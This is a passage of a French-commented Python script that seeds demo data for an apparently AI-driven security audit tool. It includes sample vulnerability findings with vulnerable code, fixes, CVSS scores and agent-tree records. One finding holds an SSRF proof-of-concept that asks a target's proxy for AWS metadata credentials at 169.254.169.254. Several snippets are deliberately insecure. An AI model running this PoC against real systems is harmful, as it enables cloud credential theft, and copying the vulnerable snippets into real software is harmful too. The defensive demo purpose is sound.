    if not str(file_path).startswith(str(UPLOAD_DIR)):
        return "Access denied", 403

    if file_path.exists():
        return send_file(file_path)
    return "File not found", 404''',
            "references": [
                {"type": "CWE", "id": "CWE-22", "url": "https://cwe.mitre.org/data/definitions/22.html"},
            ],
            "ai_confidence": 0.95,
            "cvss_score": 7.5,
            "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
            "tags": ["path-traversal", "file-read", "lfi"],
        },
        {
            "vulnerability_type": VulnerabilityType.SSRF,
            "severity": VulnerabilitySeverity.HIGH,
            "title": "Faille SSRF dans le service de proxy",
            "description": "Le service de proxy envoie une requête vers l'URL fournie par l'utilisateur sans vérifier la destination. Un attaquant peut ainsi accéder au réseau interne ou au service de métadonnées du cloud.",
            "file_path": "app/routes/proxy.py",
            "line_start": 42,
            "line_end": 50,
            "function_name": "proxy_request",
            "code_snippet": '''@app.route('/api/proxy')
def proxy_request():
    target_url = request.args.get('url')
    # Danger : requête directe vers l'URL fournie par l'utilisateur
    response = requests.get(target_url)
    return response.content''',
            "source": "request.args.get('url')",
            "sink": "requests.get(target_url)",
            "status": FindingStatus.VERIFIED,
            "is_verified": True,
            "verification_method": "Vérification en bac à sable - Accès au service de métadonnées interne réussi",
            "verification_result": {"success": True, "payload": "http://169.254.169.254/latest/meta-data/"},
            "has_poc": True,
            "poc_code": '''import requests

# PoC SSRF - Accès aux métadonnées AWS
target_url = "http://target.com/api/proxy"
payload = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"

response = requests.get(target_url, params={"url": payload})
print(f"AWS Credentials:\\n{response.text}")''',
            "suggestion": "Valider les URL avec une liste blanche et interdire les adresses internes et les services de métadonnées",
            "fix_code": '''from urllib.parse import urlparse
import ipaddress

ALLOWED_HOSTS = ['api.example.com', 'cdn.example.com']

def is_safe_url(url):
    parsed = urlparse(url)

    # Vérifie le protocole
    if parsed.scheme not in ['http', 'https']:
        return False

    # Vérifie que l'hôte est dans la liste blanche
    if parsed.hostname not in ALLOWED_HOSTS:
        return False

    # Vérifie s'il s'agit d'une adresse interne
    try:
        ip = ipaddress.ip_address(parsed.hostname)
        if ip.is_private or ip.is_loopback:
            return False
    except ValueError:
        pass

    return True

@app.route('/api/proxy')
def proxy_request():
    target_url = request.args.get('url')

    if not is_safe_url(target_url):
        return "Invalid URL", 400

    response = requests.get(target_url, timeout=5)
    return response.content''',
            "references": [
                {"type": "CWE", "id": "CWE-918", "url": "https://cwe.mitre.org/data/definitions/918.html"},
                {"type": "OWASP", "id": "A10:2021", "url": "https://owasp.org/Top10/A10_2021-Server-Side_Request_Forgery_%28SSRF%29/"},
            ],
            "ai_confidence": 0.94,
            "cvss_score": 8.6,
            "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N",
            "tags": ["owasp-top10", "ssrf", "cloud-metadata"],
        },
        {
            "vulnerability_type": VulnerabilityType.HARDCODED_SECRET,
            "severity": VulnerabilitySeverity.MEDIUM,
            "title": "Clé d'API codée en dur (faux positif)",
            "description": "Une clé d'API codée en dur a été trouvée dans un fichier de configuration. Après vérification, c'est une valeur fictive dans un modèle de configuration.",
            "file_path": "app/config.py.example",
            "line_start": 15,
            "line_end": 18,
            "code_snippet": '''# Exemple de configuration - à copier vers config.py avec les vraies valeurs
API_KEY = "your-api-key-here"  # À remplacer par la vraie clé
SECRET_KEY = "change-this-secret"  # À remplacer par une chaîne aléatoire''',
            "status": FindingStatus.FALSE_POSITIVE,
            "is_verified": False,
            "verification_method": "Revue de code - Modèle de configuration confirmé",
            "verification_result": {"is_example": True, "reason": "File is .example template, not production config"},
            "suggestion": "Veiller à ce que les fichiers .example ne soient pas utilisés tels quels et exclure la vraie configuration dans .gitignore",
            "ai_confidence": 0.85,
            "tags": ["false-positive", "configuration"],
        },
        {
            "vulnerability_type": VulnerabilityType.WEAK_CRYPTO,
            "severity": VulnerabilitySeverity.MEDIUM,
            "title": "Mots de passe stockés avec l'algorithme MD5 non sûr",
            "description": "Les mots de passe sont hachés avec MD5, un algorithme cassé, et sans sel. Ils sont vulnérables aux tables arc-en-ciel et à la force brute.",
            "file_path": "app/utils/crypto.py",
            "line_start": 8,
            "line_end": 12,
            "function_name": "hash_password",
            "code_snippet": '''import hashlib

def hash_password(password):
    # Danger : MD5 non sûr et sans sel
    return hashlib.md5(password.encode()).hexdigest()''',
            "status": FindingStatus.VERIFIED,
            "is_verified": True,
            "verification_method": "Revue de code - Algorithme de hachage faible confirmé",
            "suggestion": "Utiliser un algorithme dédié aux mots de passe, comme bcrypt, Argon2 ou PBKDF2",
            "fix_code": '''import bcrypt

def hash_password(password):
    # Correction : hachage sécurisé du mot de passe avec bcrypt
    salt = bcrypt.gensalt(rounds=12)
    return bcrypt.hashpw(password.encode(), salt).decode()

def verify_password(password, hashed):
    return bcrypt.checkpw(password.encode(), hashed.encode())''',
            "references": [
                {"type": "CWE", "id": "CWE-327", "url": "https://cwe.mitre.org/data/definitions/327.html"},
                {"type": "CWE", "id": "CWE-916", "url": "https://cwe.mitre.org/data/definitions/916.html"},
            ],
            "ai_confidence": 0.97,
            "cvss_score": 6.5,
            "cvss_vector": "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:L/A:N",
            "tags": ["cryptography", "password-storage", "md5"],
        },
        {
            "vulnerability_type": "security_misconfiguration",
            "severity": VulnerabilitySeverity.LOW,
            "title": "Mode débogage actif en production",
            "description": "L'application Flask est en mode débogage en production, ce qui peut divulguer des informations sensibles et permettre l'exécution de code à distance.",
            "file_path": "app/__init__.py",
            "line_start": 25,
            "line_end": 28,
            "code_snippet": '''# Configuration de l'application
app = Flask(__name__)
app.debug = True  # Attention : à désactiver en production
app.secret_key = 'development-key'  # Attention : utiliser une clé sûre''',
            "status": FindingStatus.NEEDS_REVIEW,
            "is_verified": False,
            "suggestion": "Désactiver le mode débogage en production et passer par des variables d'environnement",
            "fix_code": '''import os

app = Flask(__name__)
app.debug = os.environ.get('FLASK_DEBUG', 'False').lower() == 'true'
app.secret_key = os.environ.get('SECRET_KEY', os.urandom(24))''',
            "references": [
                {"type": "CWE", "id": "CWE-489", "url": "https://cwe.mitre.org/data/definitions/489.html"},
            ],
            "ai_confidence": 0.88,
            "cvss_score": 5.3,
            "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
            "tags": ["configuration", "debug-mode", "information-disclosure"],
        },
    ]

    findings = []
    for i, fdata in enumerate(findings_data):
        verified_at = None
        if fdata.get("is_verified"):
            verified_at = task.started_at + timedelta(minutes=10 + i)

        finding = AgentFinding(
            id=str(uuid.uuid4()),
            task_id=task.id,
            vulnerability_type=fdata["vulnerability_type"],
            severity=fdata["severity"],
            title=fdata["title"],
            description=fdata.get("description"),
            file_path=fdata.get("file_path"),
            line_start=fdata.get("line_start"),
            line_end=fdata.get("line_end"),
            function_name=fdata.get("function_name"),
            code_snippet=fdata.get("code_snippet"),
            source=fdata.get("source"),
            sink=fdata.get("sink"),
            dataflow_path=fdata.get("dataflow_path"),
            status=fdata.get("status", FindingStatus.NEW),
            is_verified=fdata.get("is_verified", False),
            verification_method=fdata.get("verification_method"),
            verification_result=fdata.get("verification_result"),
            verified_at=verified_at,
            has_poc=fdata.get("has_poc", False),
            poc_code=fdata.get("poc_code"),
            poc_description=fdata.get("poc_description"),
            poc_steps=fdata.get("poc_steps"),
            suggestion=fdata.get("suggestion"),
            fix_code=fdata.get("fix_code"),
            fix_description=fdata.get("fix_description"),
            references=fdata.get("references"),
            ai_explanation=fdata.get("ai_explanation"),
            ai_confidence=fdata.get("ai_confidence"),
            xai_what=fdata.get("xai_what"),
            xai_why=fdata.get("xai_why"),
            xai_how=fdata.get("xai_how"),
            xai_impact=fdata.get("xai_impact"),
            cvss_score=fdata.get("cvss_score"),
            cvss_vector=fdata.get("cvss_vector"),
            tags=fdata.get("tags"),
            created_at=task.started_at + timedelta(minutes=5 + i),
        )
        finding.fingerprint = finding.generate_fingerprint()
        findings.append(finding)
        db.add(finding)

    await db.flush()
    print(f"✓ {len(findings)} vulnérabilités créées")

    return findings


async def create_agent_tree_nodes(db: AsyncSession, task: AgentTask) -> list:
    """Crée les nœuds de l'arbre des agents"""

    nodes_data = [
        {
            "agent_id": "orchestrator-001",
            "agent_name": "Agent principal",
            "agent_type": "orchestrator",
            "parent_agent_id": None,
            "depth": 0,
            "task_description": "Coordonner l'audit et répartir les sous-tâches",
            "knowledge_modules": ["security_patterns", "vulnerability_db"],
            "status": "completed",
            "result_summary": "Audit de sécurité coordonné avec succès, 8 vulnérabilités détectées",
            "findings_count": 8,
            "iterations": 15,
            "tokens_used": 12500,
            "tool_calls": 25,
            "duration_ms": 780000,
        },
        {
            "agent_id": "analyzer-sql-001",
            "agent_name": "Agent d'analyse des injections SQL",
            "agent_type": "analyzer",
            "parent_agent_id": "orchestrator-001",
            "depth": 1,
            "task_description": "Détecter et vérifier les injections SQL",
            "knowledge_modules": ["sql_injection_patterns", "database_security"],
            "status": "completed",
            "result_summary": "1 injection SQL critique détectée et vérifiée",
            "findings_count": 1,
            "iterations": 5,
            "tokens_used": 8200,
            "tool_calls": 18,
            "duration_ms": 120000,
        },
        {
            "agent_id": "analyzer-xss-001",
            "agent_name": "Agent d'analyse XSS",
            "agent_type": "analyzer",
            "parent_agent_id": "orchestrator-001",
            "depth": 1,
            "task_description": "Détecter et vérifier les failles XSS",
            "knowledge_modules": ["xss_patterns", "frontend_security"],
            "status": "completed",
            "result_summary": "1 faille XSS stockée de gravité élevée détectée",
            "findings_count": 1,
            "iterations": 4,
            "tokens_used": 6800,
            "tool_calls": 12,
            "duration_ms": 95000,
        },
        {
            "agent_id": "analyzer-cmd-001",
            "agent_name": "Agent d'analyse des injections de commandes",
            "agent_type": "analyzer",
            "parent_agent_id": "orchestrator-001",
            "depth": 1,
            "task_description": "Détecter les injections de commandes système",
            "knowledge_modules": ["command_injection_patterns", "shell_security"],
            "status": "completed",
            "result_summary": "1 injection de commandes critique détectée",
            "findings_count": 1,
            "iterations": 4,
            "tokens_used": 7100,
            "tool_calls": 15,
            "duration_ms": 110000,
        },
        {
            "agent_id": "verifier-001",
            "agent_name": "Agent de vérification en bac à sable",
            "agent_type": "verifier",
            "parent_agent_id": "orchestrator-001",
            "depth": 1,
            "task_description": "Vérifier l'exploitabilité dans un bac à sable isolé",
            "knowledge_modules": ["exploitation_techniques", "poc_generation"],
            "status": "completed",
            "result_summary": "6 vulnérabilités vérifiées, 1 faux positif écarté",
            "findings_count": 6,
            "iterations": 8,
            "tokens_used": 11080,
            "tool_calls": 17,
            "duration_ms": 180000,
        },
    ]

    nodes = []
    for ndata in nodes_data:
        node = AgentTreeNode(
            id=str(uuid.uuid4()),
            task_id=task.id,
            agent_id=ndata["agent_id"],
            agent_name=ndata["agent_name"],
            agent_type=ndata["agent_type"],
            parent_agent_id=ndata["parent_agent_id"],
            depth=ndata["depth"],
            task_description=ndata["task_description"],
            knowledge_modules=ndata["knowledge_modules"],
            status=ndata["status"],
            result_summary=ndata["result_summary"],
            findings_count=ndata["findings_count"],
            iterations=ndata["iterations"],
            tokens_used=ndata["tokens_used"],
            tool_calls=ndata["tool_calls"],
            duration_ms=ndata["duration_ms"],
            created_at=task.started_at,
            started_at=task.started_at + timedelta(seconds=10),
            finished_at=task.completed_at,
        )
        nodes.append(node)
        db.add(node)

    await db.flush()
    print(f"✓ {len(nodes)} nœuds de l'arbre des agents créés")

    return nodes


async def main():
    """Fonction principale"""
    print("=" * 60)
    print("Création des données de démonstration de l'audit par agents")
    print("=" * 60)

    # Ouvre la connexion à la base de données
    engine = create_async_engine(settings.DATABASE_URL, echo=False, future=True)
    async_session = sessionmaker(engine, class_=AsyncSession, expire_on_commit=False)

    async with async_session() as db:
        try:
            # Récupère l'utilisateur de démonstration
            result = await db.execute(select(User).where(User.email == "demo@example.com"))
            demo_user = result.scalars().first()

            if not demo_user or not demo_user.is_active:
                print("❌ Aucun utilisateur de démonstration actif (demo@example.com)")
                print("Créez d'abord un compte de démonstration avec votre propre mot de passe")
                return

            print(f"Utilisateur de démonstration : {demo_user.email}")

            await create_demo_data(db, demo_user)

            # Crée ou récupère le projet de démonstration
            project = await get_or_create_demo_project(db, demo_user.id)

            # Crée la tâche d'agent
            task = await create_agent_demo_task(db, project, demo_user.id)

            # Crée le flux d'événements
            await create_agent_events(db, task)

            # Crée les vulnérabilités
            await create_agent_findings(db, task)

            # Crée les nœuds de l'arbre des agents
            await create_agent_tree_nodes(db, task)

            # Valide la transaction
            await db.commit()

            print("=" * 60)
            print("✅ Données de démonstration créées !")
            print(f"   ID de la tâche : {task.id}")
            print(f"   Projet : {project.name}")
            print(f"   Vulnérabilités détectées : {task.findings_count}")
            print(f"   Répartition par gravité :")
            print(f"     - Critical: {task.critical_count}")
            print(f"     - High: {task.high_count}")
            print(f"     - Medium: {task.medium_count}")
            print(f"     - Low: {task.low_count}")
            print("=" * 60)

        except Exception as e:
            await db.rollback()
            print(f"❌ Échec de la création : {e}")
            import traceback
            traceback.print_exc()
            raise


if __name__ == "__main__":
    asyncio.run(main())
